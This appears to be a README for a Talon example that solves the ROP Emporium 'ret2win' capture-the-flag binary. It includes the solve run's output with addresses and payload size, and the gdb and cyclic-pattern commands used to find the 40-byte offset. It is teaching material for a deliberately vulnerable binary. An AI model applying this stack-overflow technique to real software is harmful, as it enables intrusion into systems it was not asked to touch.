# ret2win, solved in Talon

A real challenge binary, solved end to end by [`solve.talon`](solve.talon): the
script reads the binary, finds the function that already runs a command, builds
the payload, starts the target, delivers it, and prints the flag the target
returns.

```text
$ talon run examples/ctf/ret2win/solve.talon
[EXPLOIT] ./examples/ctf/ret2win/ret2win
  arch      x86_64
  bits      64
  endian    little
  nx        on
  pie       off
  canary    off
  relro     on
  - read the target: 32 symbols, 6 PLT entries, 8 GOT entries
  - system taken from the target's PLT at 0x400560
  - ret2win() calls system at 0x400560 from its own code
  - a ret at 0x40053e goes first, so the stack is aligned when ret2win() runs
  - return into ret2win() at 0x400756: 56 bytes total
  payload   56 bytes, ready to send
Thank you!
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
```

Nothing above is hardcoded except the offset, which is a property of the
challenge: 32 bytes of buffer plus 8 bytes of saved frame pointer.

## Where the binary comes from

`ret2win` is challenge 1 of [ROP Emporium](https://ropemporium.com/), a free
teaching set of x86-64 binaries. It is vendored here so the example runs
offline; the original download is
`https://ropemporium.com/binary/ret2win.zip`, and `flag.txt` is the placeholder
file from that archive. If the copy here ever goes missing, download the
archive again and unpack it into this folder.

The binary is Linux x86-64, so the solve script runs on Linux or under WSL.

## How the offset was found

Once, by hand, and it is a fact about the challenge rather than about Talon:

```bash
python3 -c 'import sys; sys.stdout.write("Aa0Aa1Aa2Aa3...")' | ./ret2win   # crash
gdb -batch -ex run -ex 'info registers rip' --args ./ret2win < pattern.txt
cyclic_find(0x41326241)   # 40
```

A script that has to discover the offset for an unknown binary can do the same
with `cyclic()` and `cyclic_find()` over a crash dump or a `debug_attach()`
session; this challenge is small enough that stating it is clearer.

## What it demonstrates

- `Elf` reading a real binary: symbols, PLT, protections.
- `exploit ... end` finding `ret2win()` because its own code calls `system`,
  not because of its name, and adding the alignment `ret` the ABI needs.
- `process()`, `recvuntil()` and `sendline()` delivering the payload.
- `str()` turning the bytes that come back into the text with the flag in it.
